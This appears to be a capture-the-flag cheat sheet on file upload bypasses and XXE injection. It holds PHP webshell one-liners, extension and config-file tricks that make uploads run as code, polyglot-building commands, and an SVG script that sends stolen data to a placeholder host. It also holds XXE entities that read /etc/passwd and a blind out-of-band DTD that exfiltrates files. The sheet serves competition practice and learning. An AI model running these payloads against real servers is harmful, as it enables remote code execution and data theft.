---
title: File upload bypasses and XXE
category: web
tags: file upload bypass extension content-type magic bytes polyglot php webshell .htaccess phtml double extension null byte svg xss xxe external entity doctype file:// php://filter blind xxe oob dtd xlsx docx svg imagemagick exiftool zip slip
sources: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files, https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection, https://book.hacktricks.wiki/en/pentesting-web/file-upload/index.html, https://book.hacktricks.wiki/en/pentesting-web/xxe-xee-xml-external-entity.html, https://portswigger.net/web-security/file-upload, https://portswigger.net/web-security/xxe
author: researcher
---

# File upload bypasses and XXE

## Upload: find what is actually checked
**When you see:** an avatar/document upload, "only images allowed".
**Try:** upload a real PNG first and note where it lands (`/uploads/<name>`), whether the name is kept, and whether the file is served raw. Then change one thing at a time with Burp: extension, `Content-Type`, magic bytes.
```text
shell.php  shell.php5  shell.phtml  shell.pHp  shell.php.png  shell.png.php  shell.php%00.png  shell.php.  shell.php::$DATA (IIS)
Content-Type: image/png    with body starting GIF89a;  <?php system($_GET['c']); ?>
```
**Pitfalls:** if files are renamed to random `.png`, PHP won't execute them: look for an LFI to include the upload instead (see LFI note).

## Upload: server config tricks
```text
.htaccess (Apache, if allowed):   AddType application/x-httpd-php .png
.user.ini (PHP-FPM/nginx):        auto_prepend_file=shell.png
web.config (IIS):                 handler mapping that executes .config
```
Upload the config file first, then a `.png` containing PHP.

## Upload: polyglots and metadata payloads
```bash
exiftool -Comment='<?php system($_GET["c"]); ?>' cat.png -o shell.png.php   # valid image + PHP
printf 'GIF89a;\n<?php echo file_get_contents("/flag.txt"); ?>' > a.gif.php
```
Image re-processing (GD) strips comments: put the payload in a part GD keeps (PNG IDAT trick) or target a different parser.

## Upload: SVG, HTML and XML formats
SVG is XML: it gives stored XSS when served inline and XXE if parsed server-side.
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('/flag').then(r=>r.text()).then(t=>location='//HOOK/?'+btoa(t))"/>
```
Also try `.html`, `.xml`, `.xlsx`/`.docx` (zip of XML → XXE), and zip uploads that are extracted (zip slip: entries named `../../var/www/html/x.php`).

## XXE: classic file read
**When you see:** XML bodies, `Content-Type: application/xml`, SOAP, RSS/SVG/DOCX imports, or JSON endpoints that also accept XML (switch the content type).
```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r><name>&x;</name></r>
```
PHP source / binary-safe read: `SYSTEM "php://filter/convert.base64-encode/resource=index.php"`. Directory listing works in Java with `file:///`.
**Pitfalls:** the entity must be reflected somewhere; if nothing is echoed, go blind (next section).

## XXE: blind / out-of-band
Host a DTD on a server the target can reach (on the venue LAN: the hub's request catcher or `python3 -m http.server`).
```xml
<!-- evil.dtd -->
<!ENTITY % f SYSTEM "file:///flag.txt">
<!ENTITY % e "<!ENTITY &#x25; x SYSTEM 'http://LAN-IP:8000/?d=%f;'>">
%e; %x;
<!-- request -->
<!DOCTYPE r [<!ENTITY % d SYSTEM "http://LAN-IP:8000/evil.dtd"> %d;]><r/>
```
Error-based variant: point the second entity at `file:///nonexistent/%f;` so the error message contains the file.
**Pitfalls:** files with newlines break URLs: use `php://filter` base64 when the backend is PHP.

## XXE in Office files and SVG
```bash
mkdir x && cd x && unzip ../doc.docx && sed -i 's|<?xml version="1.0" encoding="UTF-8" standalone="yes"?>|&<!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag.txt">]>|' word/document.xml && sed -i 's|<w:t>Hello|<w:t>\&x;|' word/document.xml && zip -r ../evil.docx .
```
